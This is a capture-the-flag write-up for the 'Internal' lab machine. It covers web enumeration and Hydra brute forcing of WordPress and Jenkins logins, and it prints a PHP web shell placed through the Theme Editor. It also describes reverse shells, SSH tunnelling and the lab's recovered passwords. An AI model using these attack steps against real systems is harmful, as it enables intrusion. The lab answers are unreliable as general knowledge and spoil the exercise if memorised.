# Overview

Internal is a Linux machine that combines web exploitation with Linux privilege escalation. The room starts with a fairly small attack surface, but after some web enumeration it reveals a WordPress installation that becomes the initial entry point.

The attack path consists of discovering valid credentials, gaining administrator access to WordPress, obtaining remote code execution through the Theme Editor, escalating to a local user via exposed credentials, and finally compromising an internal Jenkins instance to gain root access.

## Nmap Scan

As usual, I started by identifying the services exposed by the target.

```bash
nmap -sC -sV 10.112.147.231
```

The scan identified only two open ports.

At this point there was no obvious vulnerability, so the web server looked like the best place to continue the enumeration.

![01-nmap-scan.png](images/01-nmap-scan.png)


## Full TCP Port Scan

Before moving on, I performed a full TCP scan to make sure there were no additional services listening on non-standard ports.

```bash
nmap -p- -T4 10.112.147.231
```

The scan confirmed that only ports **22** and **80** were accessible.

Although this didn't reveal anything new, it confirmed that the machine had a relatively small attack surface and that the web application would most likely be the initial entry point.

![02-full-port-scan.png](images/02-full-port-scan.png)

# Web Enumeration

Since HTTP was available, I continued by searching for hidden directories.

```bash
gobuster dir \-u http://internal.thm \-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

Gobuster discovered several interesting locations.

- `/blog`
- `/wordpress`
- `/phpmyadmin`

The `/blog` directory immediately stood out because it contained a WordPress installation, while `/phpmyadmin` suggested that a database service was also present on the system.

![03-gobuster.png](images/03-gobuster.png)

# WordPress Enumeration

With WordPress identified, I switched to WPScan to gather more information about the application.

```bash
wpscan \--url http://internal.thm/blog \-e u,vp,vt
```

The scan revealed several useful details:

- WordPress version **5.4.2**
- XML-RPC enabled
- Twenty Seventeen theme
- A valid username: **admin**

No vulnerable plugins or themes were identified, but discovering a valid username made a password attack much more realistic.

![04-wpscan.png](images/04-wpscan.png)

# Initial Access

Since a valid administrator username had already been identified, the next step was attempting a password attack against the WordPress login page.

Hydra was used with the RockYou wordlist.

```bash
hydra \-l admin \-P /usr/share/wordlists/rockyou.txt \internal.thm \http-post-form \"/blog/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&testcookie=1:F=The password you entered"
```

After only a short time, Hydra recovered valid credentials.

```
Username: admin
Password: my2boys
```

These credentials provided administrative access to the WordPress dashboard.

![05-hydra-wordpress.png](images/05-hydra-wordpress.png)

# WordPress Administrator Access

Using the recovered credentials, I logged into the WordPress administration panel.

Having administrator privileges significantly changed the situation. Instead of looking for a software vulnerability, I could now modify theme files directly, making remote code execution possible without exploiting any additional weaknesses.

![06-wordpress-dashboard.png](images/06-wordpress-dashboard.png)


# Remote Code Execution

With administrator access to WordPress, I looked for a way to execute commands on the target. The built-in **Theme Editor** made this possible without uploading any plugins or additional files.

I opened the **404.php** template of the active theme and replaced its contents with a simple PHP web shell.

```php
<?php
if(isset($_GET['cmd'])){
    system($_GET['cmd']);
}
?>
```

Saving the modified template allowed commands to be executed directly from the browser by passing them through the `cmd` parameter.

![07-theme-editor.png](images/07-theme-editor.png)

## Verifying Command Execution

Before attempting a reverse shell, I verified that the PHP code was executing correctly.

Accessing the modified page with the following parameter:

```
/404.php?cmd=id
```

returned:

```
uid=33(www-data)
gid=33(www-data)
groups=33(www-data)
```

This confirmed that arbitrary system commands were being executed as the **www-data** user.

![08-web-shell.png](images/08-web-shell.png)

# Reverse Shell

After confirming remote code execution, I started a Netcat listener on my attack machine.

```bash
nc -lvnp 4444
```

Using the web shell, I executed a Bash reverse shell and received an interactive connection.

The shell connected successfully as:

```
www-data
```

![10-reverse-shell.png](images/10-reverse-shell.png)

## Initial Enumeration

With an interactive shell available, I performed some basic enumeration to understand the environment.

```bash
whoami
hostname
pwd
id
ls /home
```

The shell confirmed that I was running as **www-data**, and enumeration showed that the system contained a local user named **aubreanna**.

![11-enumeration.png](images/11-enumeration.png)

# Looking for Sensitive Files

The next step was searching for files that might contain credentials or configuration information.

While inspecting the `/opt` directory, I found an interesting file.

```bash
ls -la /opt
```

The directory contained:

```
wp-save.txt
```

This file looked promising, so I opened it.

![12-opt-directory.png](images/12-opt-directory.png)

## Credential Discovery

Reading the file revealed stored credentials.

```bash
cat /opt/wp-save.txt
```

```
Bill,

Aubreanna needed these credentials for something later.
Let her know you have them and where they are.

aubreanna:bubb13guM!@#123
```

These credentials appeared to belong to the local user discovered during the previous enumeration.

Rather than continuing to enumerate the system as **www-data**, I decided to test them for SSH access.

![13-wp-save-credentials.png](images/13-wp-save-credentials.png)

# SSH Access

The recovered credentials were valid for SSH.

```bash
ssh aubreanna@internal.thm
```

After authenticating, I obtained a fully interactive shell as **aubreanna**, which provided a much more stable environment for the next stage of the attack.



# User Flag

Inside the user's home directory, I located the first flag.

```bash
cat ~/user.txt
```

The user flag confirmed successful compromise of the first local account.

![15-user-flag.png](images/15-user-flag.png)

# Internal Jenkins Enumeration

After obtaining access as **aubreanna**, I continued enumerating the user's home directory for anything that might help with privilege escalation.

One file immediately stood out.

```bash
cat ~/jenkins.txt
```

The file contained the following message:

```
Internal Jenkins service is running on 172.17.0.2:8080
```

This indicated that a Jenkins instance was running internally inside a Docker network and was not directly accessible from outside the machine.

![16-jenkins-discovery.png](images/16-jenkins-discovery.png)

# Accessing Jenkins

Since Jenkins was only listening on an internal IP address, I created an SSH tunnel to forward the service to my attack machine.

```bash
ssh -L 8080:172.17.0.2:8080 aubreanna@internal.thm
```

Once the tunnel was established, Jenkins became available locally through:

```
http://127.0.0.1:8080
```

The login page was now accessible from my browser.

---

# Recovering Jenkins Credentials

The Jenkins login page required authentication, so I performed another password attack using Hydra.

```bash
hydra \-l admin \-P /usr/share/wordlists/rockyou.txt \127.0.0.1 -s 8080 \http-post-form \"/j_acegi_security_check:j_username=^USER^&j_password=^PASS^&from=%2F&Submit=Sign+in:F=Invalid username or password"
```

After a short time, Hydra successfully recovered valid Jenkins credentials.

```
Username: admin
Password: spongebob
```

These credentials allowed me to log into the Jenkins administrative interface.

![17-hydra-jenkins.png](images/17-hydra-jenkins.png)

# Jenkins Remote Code Execution

After logging into Jenkins, I navigated to:

```
Manage Jenkins

↓

Script Console
```

The Script Console allows administrators to execute Groovy code directly on the Jenkins server.

Using a Groovy reverse shell, I established another connection back to my attack machine.

![18-script-console.png](images/18-script-console.png)

# Jenkins Reverse Shell

A new reverse shell connected back successfully.

Unlike the previous shell, this session was running as the **jenkins** user.

```bash
whoami
```

```
jenkins
```

Having direct access to the Jenkins environment provided access to additional files that were not available to the **www-data** user.

![19-jenkins-shell.png](images/19-jenkins-shell.png)

# Root Credentials

While enumerating the filesystem as **jenkins**, I found another interesting file inside the `/opt` directory.

```bash
cat /opt/note.txt
```

The file contained the root user's password.

```
root
tr0ub13guM!@#123
```

Instead of exploiting a kernel vulnerability or misconfigured sudo permissions, the room relied on credential reuse to complete the privilege escalation.

With the recovered password, I returned to my SSH session as **aubreanna** and switched to the root account.

```bash
su root
```

Authentication succeeded without any additional exploitation.

![20-root-flag.png](images/20-root-flag.png)
